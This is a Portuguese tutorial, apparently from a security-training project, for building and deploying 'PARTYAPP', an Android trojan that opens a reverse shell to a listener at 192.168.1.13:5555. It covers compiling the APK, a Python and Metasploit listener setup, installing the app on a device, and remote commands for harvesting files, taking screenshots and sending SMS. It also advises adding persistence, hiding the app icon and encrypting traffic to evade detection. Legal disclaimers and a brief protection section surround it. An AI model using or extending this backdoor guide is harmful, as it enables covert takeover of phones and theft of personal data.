# Guia Completo - PARTYAPP (Android Reverse Shell Trojan)

---

## 👋 Olá! Eu sou o Bash!

Fiz um tutorial bem explicado sobre este projeto. Qualquer coisa, tamo aí! 😊

---

## 📋 Índice
1. [Visão Geral](#visão-geral)
2. [O que o Aplicativo Faz](#o-que-o-aplicativo-faz)
3. [Estrutura do Projeto](#estrutura-do-projeto)
4. [Pré-requisitos](#pré-requisitos)
5. [Como Compilar o APK](#como-compilar-o-apk)
6. [Configuração do Servidor](#configuração-do-servidor)
7. [Instalação no Dispositivo Android](#instalação-no-dispositivo-android)
8. [Como Receber a Conexão](#como-receber-a-conexão)
9. [Como Enviar Comandos](#como-enviar-comandos)
10. [Detalhes Técnicos](#detalhes-técnicos)
11. [Modificações e Personalização](#modificações-e-personalização)
12. [Avisos de Segurança](#avisos-de-segurança)

---

## 🎯 Visão Geral

O **PARTYAPP** é um aplicativo Android que funciona como um backdoor/reverse shell. Quando instalado e executado em um dispositivo Android, ele estabelece uma conexão reversa com um servidor remoto, permitindo que o atacante execute comandos no dispositivo de forma remota.

**IMPORTANTE**: Este código é apenas para fins educacionais e testes de segurança autorizados. O uso não autorizado é ilegal.

---

## 🔍 O que o Aplicativo Faz

### Funcionalidades Principais:

1. **Copia o binário Netcat**: Extrai o arquivo `nc` (netcat) dos assets do APK para o diretório privado do aplicativo
2. **Torna o arquivo executável**: Aplica permissões de execução (chmod 755) no binário netcat
3. **Estabelece conexão reversa**: Conecta-se automaticamente a um servidor remoto (IP: `192.168.1.13`, Porta: `5555`)
4. **Executa comandos remotos**: Recebe comandos do servidor e os executa no dispositivo
5. **Envia resultados**: Retorna a saída dos comandos executados para o servidor

### Fluxo de Funcionamento:

```
Dispositivo Android → Conecta ao Servidor → Recebe Comando → Executa → Envia Resultado
```

---

## 📁 Estrutura do Projeto

```
PARTYAPP/
├── app/
│   ├── build.gradle              # Configurações de build do app
│   ├── src/
│   │   └── main/
│   │       ├── AndroidManifest.xml    # Permissões e configurações
│   │       ├── assets/
│   │       │   └── nc                  # Binário netcat (ELF ARM)
│   │       ├── java/com/cloudsectraining/partyapp/
│   │       │   └── MainActivity.java   # Código principal
│   │       └── res/                     # Recursos (layouts, imagens, etc.)
│   └── libs/
├── build.gradle                  # Configurações do projeto
├── settings.gradle               # Configurações do Gradle
└── gradle/                       # Wrapper do Gradle
```

### Arquivos Importantes:

- **MainActivity.java**: Contém toda a lógica do reverse shell
- **AndroidManifest.xml**: Define permissões (INTERNET) e configurações do app
- **assets/nc**: Binário netcat compilado para ARM (alternativa não utilizada no código atual)

---

## 🛠️ Pré-requisitos

### Para Compilar:

1. **Android Studio** (recomendado) ou SDK do Android
2. **Java JDK 8 ou superior**
3. **Android SDK** com:
   - Android SDK Platform 28 (Android 9.0)
   - Build Tools
   - Android Support Library

### Para Testar:

1. **Dispositivo Android** ou emulador (API 24+)
2. **Servidor Linux/Windows** para receber conexões
3. **Rede**: Dispositivo e servidor na mesma rede ou acesso público configurado

---

## 🔨 Como Compilar o APK

### Método 1: Usando Android Studio

1. **Abrir o Projeto**:
   ```bash
   # Abra o Android Studio e selecione "Open an existing project"
   # Navegue até a pasta PARTYAPP
   ```

2. **Sincronizar Gradle**:
   - O Android Studio irá sincronizar automaticamente
   - Aguarde o download das dependências

3. **Compilar o APK**:
   - Menu: `Build` → `Build Bundle(s) / APK(s)` → `Build APK(s)`
   - Ou use o atalho: `Ctrl+F9` (Linux/Windows) ou `Cmd+F9` (Mac)

4. **Localizar o APK**:
   - O APK será gerado em: `app/build/outputs/apk/debug/app-debug.apk`

### Método 2: Usando Linha de Comando (Gradle)

1. **Navegar até o diretório do projeto**:
   ```bash
   cd /caminho/para/PARTYAPP
   ```

2. **Dar permissão de execução ao Gradle Wrapper**:
   ```bash
   chmod +x gradlew
   ```

3. **Compilar o APK**:
   ```bash
   ./gradlew assembleDebug
   ```

4. **Localizar o APK**:
   ```bash
   # O APK estará em:
   app/build/outputs/apk/debug/app-debug.apk
   ```

### Método 3: Compilar APK Release (Otimizado)

```bash
./gradlew assembleRelease
```

**Nota**: Para assinar o APK release, você precisará configurar uma keystore. Para testes, use o modo debug.

---

## 🖥️ Configuração do Servidor

### Passo 1: Configurar o IP e Porta no Código

Antes de compilar, você precisa alterar o IP e porta no arquivo `MainActivity.java`:

```java
// Linha 43-44 em MainActivity.java
String serverip = "192.168.1.13";  // Altere para o IP do seu servidor
int port = 5555;                    // Altere a porta se necessário
```

**Para descobrir seu IP**:
- **Linux/Mac**: `ifconfig` ou `ip addr`
- **Windows**: `ipconfig`
- **IP Público**: Use serviços como `whatismyip.com` (se o dispositivo estiver em outra rede)

### Passo 2: Escolher o Método de Recepção

#### Opção A: Usando Netcat (Mais Simples)

```bash
# No servidor Linux/Mac
nc -lvp 5555

# No servidor Windows (use ncat do Nmap)
ncat -lvp 5555
```

#### Opção B: Usando Python (Mais Controle)

Crie um arquivo `server.py`:

```python
#!/usr/bin/env python3
import socket
import sys

HOST = '0.0.0.0'  # Escuta em todas as interfaces
PORT = 5555

def main():
    server_socket = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server_socket.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server_socket.bind((HOST, PORT))
    server_socket.listen(1)
    
    print(f"[*] Servidor escutando em {HOST}:{PORT}")
    print("[*] Aguardando conexão do dispositivo Android...")
    
    client_socket, addr = server_socket.accept()
    print(f"[+] Conexão recebida de {addr[0]}:{addr[1]}")
    
    try:
        while True:
            command = input("shell> ")
            if command.lower() in ['exit', 'quit']:
                break
            
            if command.strip():
                # Envia comando
                client_socket.send((command + "\n").encode())
                
                # Recebe resposta
                response = client_socket.recv(4096).decode('utf-8', errors='ignore')
                if response:
                    print(response)
    except KeyboardInterrupt:
        print("\n[*] Encerrando servidor...")
    finally:
        client_socket.close()
        server_socket.close()

if __name__ == "__main__":
    main()
```

Execute:
```bash
python3 server.py
```

#### Opção C: Usando Metasploit (Avançado)

```bash
# Iniciar Metasploit
msfconsole

# Usar handler de reverse shell
use exploit/multi/handler
set payload android/shell/reverse_tcp
set LHOST 192.168.1.13
set LPORT 5555
exploit
```

### Passo 3: Configurar Firewall

Se estiver usando um servidor remoto, abra a porta no firewall:

```bash
# Linux (UFW)
sudo ufw allow 5555/tcp

# Linux (iptables)
sudo iptables -A INPUT -p tcp --dport 5555 -j ACCEPT

# Windows Firewall
# Adicione uma regra de entrada para a porta 5555
```

---

## 📱 Instalação no Dispositivo Android

### Passo 1: Habilitar Fontes Desconhecidas

1. Vá em **Configurações** → **Segurança**
2. Ative **"Fontes desconhecidas"** ou **"Instalar apps desconhecidos"**
3. Selecione o app que permitirá a instalação (navegador, gerenciador de arquivos, etc.)

### Passo 2: Transferir o APK

**Método 1: USB (ADB)**
```bash
# Conecte o dispositivo via USB e ative depuração USB
adb install app-debug.apk
```

**Método 2: Transferência Manual**
- Copie o APK para o dispositivo via USB, Bluetooth ou download
- Abra o arquivo no dispositivo e instale

**Método 3: Servidor HTTP Simples**
```bash
# No computador, na pasta do APK
python3 -m http.server 8000

# No dispositivo, acesse: http://SEU_IP:8000/app-debug.apk
```

### Passo 3: Instalar o APK

1. Abra o arquivo `.apk` no dispositivo
2. Toque em **"Instalar"**
3. Aceite as permissões (se solicitado)
4. Aguarde a instalação

### Passo 4: Executar o Aplicativo

1. Abra o app **"PARTY APP"** no dispositivo
2. O app iniciará automaticamente a conexão reversa
3. A interface mostrará apenas "Hello World!" (o app funciona em background)

---

## 📡 Como Receber a Conexão

### Usando Netcat (Recomendado para Iniciantes)

1. **Inicie o servidor netcat**:
   ```bash
   nc -lvp 5555
   ```

2. **Aguarde a conexão**:
   ```
   listening on [any] 5555 ...
   connect to [192.168.1.13] from (UNKNOWN) [192.168.1.14] 54321
   ```

3. **Quando conectar, você verá**:
   - A conexão será estabelecida
   - Você poderá enviar comandos diretamente

### Usando Python (Mais Robusto)

1. **Execute o servidor Python**:
   ```bash
   python3 server.py
   ```

2. **Aguarde a mensagem**:
   ```
   [*] Servidor escutando em 0.0.0.0:5555
   [*] Aguardando conexão do dispositivo Android...
   ```

3. **Quando conectar**:
   ```
   [+] Conexão recebida de 192.168.1.14:54321
   shell>
   ```

### Verificando se a Conexão Funcionou

- O servidor mostrará uma mensagem de conexão estabelecida
- Você verá um prompt (`shell>` ou similar)
- Se não conectar, verifique:
  - IP e porta no código
  - Firewall do servidor
  - Rede do dispositivo
  - Se o app foi executado no dispositivo

---

## ⌨️ Como Enviar Comandos

### Comandos Básicos do Android (Linux)

Uma vez conectado, você pode executar comandos do shell Android:

```bash
# Verificar usuário
id

# Listar arquivos
ls -la

# Ver informações do sistema
uname -a
cat /proc/version

# Ver processos
ps

# Ver informações da bateria
dumpsys battery

# Ver localização (se disponível)
dumpsys location

# Listar apps instalados
pm list packages

# Ver informações de rede
ifconfig
netstat -an

# Ver logs do sistema
logcat -d

# Copiar arquivo (exemplo)
cp /sdcard/arquivo.txt /data/local/tmp/

# Executar comando como root (se disponível)
su -c "comando"
```

### Exemplos de Uso

**1. Coletar Informações do Dispositivo**:
```bash
shell> uname -a
shell> getprop ro.build.version.release
shell> getprop ro.product.model
```

**2. Listar Arquivos Sensíveis**:
```bash
shell> ls -la /sdcard/
shell> ls -la /sdcard/Download/
```

**3. Capturar Screenshot** (requer root):
```bash
shell> su -c "screencap -p /sdcard/screenshot.png"
```

**4. Enviar SMS** (requer permissões):
```bash
shell> am start -a android.intent.action.SENDTO -d sms:+5511999999999 --es sms_body "Mensagem"
```

### Limitações

- **Sem Root**: Muitos comandos requerem privilégios de root
- **Permissões do App**: O app só tem permissão INTERNET, comandos que precisam de outras permissões podem falhar
- **Android 10+**: Restrições de segurança mais rigorosas podem limitar funcionalidades

---

## 🔧 Detalhes Técnicos

### Como Funciona o Código

#### 1. Método `onCreate()`
```java
protected void onCreate(Bundle savedInstanceState) {
    copyFile("nc");              // Copia netcat dos assets
    changePermissions("nc");      // Torna executável
    getJavaReverseShell();       // Inicia conexão reversa
}
```

#### 2. Método `getJavaReverseShell()`
- Cria uma thread separada para não bloquear a UI
- Conecta-se ao servidor via Socket TCP
- Loop infinito que:
  - Recebe comandos do servidor (`in.readLine()`)
  - Executa comandos via `Runtime.getRuntime().exec()`
  - Lê a saída do comando
  - Envia resultado de volta ao servidor

#### 3. Método `copyFile()`
- Abre o arquivo `nc` dos assets
- Copia para `/data/data/com.cloudsectraining.partyapp/app_files/nc`
- Usa buffer de 1024 bytes para eficiência

#### 4. Método `changePermissions()`
- Executa `chmod 755` no arquivo copiado
- Permite execução do binário netcat (não usado no método atual)

### Protocolo de Comunicação

```
Cliente (Android)                Servidor
     |                               |
     |---- Conecta TCP ------------->|
     |<--- Envia Comando ------------|
     |---- Executa Comando           |
     |---- Envia Resultado --------->|
     |<--- Envia Comando ------------|
     |---- Executa Comando           |
     |---- Envia Resultado --------->|
     |          ...                  |
```

### Permissões Necessárias

No `AndroidManifest.xml`:
```xml
<uses-permission android:name="android.permission.INTERNET"></uses-permission>
```

Esta é a única permissão explícita. Outras funcionalidades podem requerer permissões adicionais:
- `READ_EXTERNAL_STORAGE`: Para acessar arquivos
- `WRITE_EXTERNAL_STORAGE`: Para escrever arquivos
- `ACCESS_FINE_LOCATION`: Para GPS
- `READ_SMS`: Para ler SMS
- Etc.

---

## 🎨 Modificações e Personalização

### 1. Alterar IP e Porta

Edite `MainActivity.java`, linhas 43-44:
```java
String serverip = "SEU_IP_AQUI";
int port = SUA_PORTA_AQUI;
```

### 2. Adicionar Reconexão Automática

Adicione um loop de reconexão em `getJavaReverseShell()`:
```java
while(true) {
    try {
        // ... código de conexão ...
    } catch(Exception e) {
        Thread.sleep(5000); // Aguarda 5 segundos antes de tentar novamente
    }
}
```

### 3. Adicionar Persistência

Para manter a conexão mesmo após fechar o app, use um `Service`:
```java
public class BackdoorService extends Service {
    // Mover lógica do reverse shell para aqui
}
```

### 4. Ocultar o App da Lista de Apps

No `AndroidManifest.xml`, remova o `LAUNCHER` category:
```xml
<!-- Remover estas linhas -->
<category android:name="android.intent.category.LAUNCHER" />
```

### 5. Adicionar Criptografia

Use SSL/TLS para criptografar a comunicação:
```java
SSLSocketFactory factory = (SSLSocketFactory) SSLSocketFactory.getDefault();
SSLSocket socket = (SSLSocket) factory.createSocket(host, port);
```

### 6. Usar o Binário Netcat (Método Alternativo)

Descomente o método `getReverseShell()` e comente `getJavaReverseShell()`:
```java
// getJavaReverseShell();
getReverseShell();
```

---

## ⚠️ Avisos de Segurança

### ⚠️ AVISO LEGAL IMPORTANTE

1. **Uso Ilegal é Crime**: Usar este código para acessar dispositivos sem autorização é **ILEGAL** e pode resultar em:
   - Processos criminais
   - Multas
   - Prisão
   - Responsabilidade civil

2. **Apenas para Fins Educacionais**: Este código deve ser usado apenas para:
   - Aprendizado sobre segurança
   - Testes em seus próprios dispositivos
   - Pesquisa autorizada
   - Penetration testing com autorização escrita

3. **Responsabilidade**: O autor deste guia não se responsabiliza pelo uso indevido deste código.

### Proteções e Detecções

Este tipo de malware pode ser detectado por:

- **Antivírus**: A maioria dos antivírus detecta reverse shells
- **Análise de Tráfego**: Firewalls e IDS podem detectar conexões suspeitas
- **Análise Estática**: Ferramentas como VirusTotal analisam o APK
- **Análise Dinâmica**: Sandboxes podem detectar comportamento malicioso

### Como Proteger-se

1. **Não instale APKs de fontes desconhecidas**
2. **Use antivírus no dispositivo**
3. **Mantenha o sistema atualizado**
4. **Revise permissões dos apps**
5. **Use firewall no dispositivo** (se disponível

---

## 📚 Recursos Adicionais

### Ferramentas Úteis

- **ADB (Android Debug Bridge)**: Para instalar e depurar
- **APKTool**: Para descompilar e analisar APKs
- **JADX**: Decompilador Java para Android
- **Burp Suite**: Para análise de tráfego de rede
- **Frida**: Para análise dinâmica de apps

### Aprendizado

- Android Security
- Reverse Engineering
- Network Security
- Malware Analysis

---

## 🐛 Troubleshooting

### Problema: APK não compila

**Solução**:
- Verifique se o Android SDK está instalado
- Sincronize o Gradle: `./gradlew --refresh-dependencies`
- Limpe o projeto: `./gradlew clean`

### Problema: Conexão não estabelece

**Soluções**:
1. Verifique se o IP e porta estão corretos
2. Confirme que o servidor está escutando: `netstat -an | grep 5555`
3. Teste conectividade: `ping SEU_IP` do dispositivo
4. Verifique firewall do servidor
5. Confirme que o app foi executado no dispositivo

### Problema: Comandos não retornam resultado

**Soluções**:
1. Alguns comandos podem não ter saída
2. Verifique se o comando existe no Android: `which comando`
3. Comandos que requerem interação podem travar
4. Use `timeout` para comandos que podem demorar

### Problema: App fecha imediatamente

**Soluções**:
1. Verifique os logs: `adb logcat | grep partyapp`
2. Confirme que a permissão INTERNET está no manifest
3. Verifique se há erros de compilação

---

## 📝 Notas Finais

Este guia fornece uma visão completa do projeto PARTYAPP. Lembre-se:

- ✅ Use apenas para fins educacionais
- ✅ Teste apenas em seus próprios dispositivos
- ✅ Obtenha autorização escrita antes de testes em outros dispositivos
- ❌ Não use para atividades ilegais
- ❌ Não distribua APKs maliciosos

**Conhecimento é poder, use-o responsavelmente.**

---

**Versão do Guia**: 1.0  
**Data**: 2024  
**Autor**: Documentação Técnica
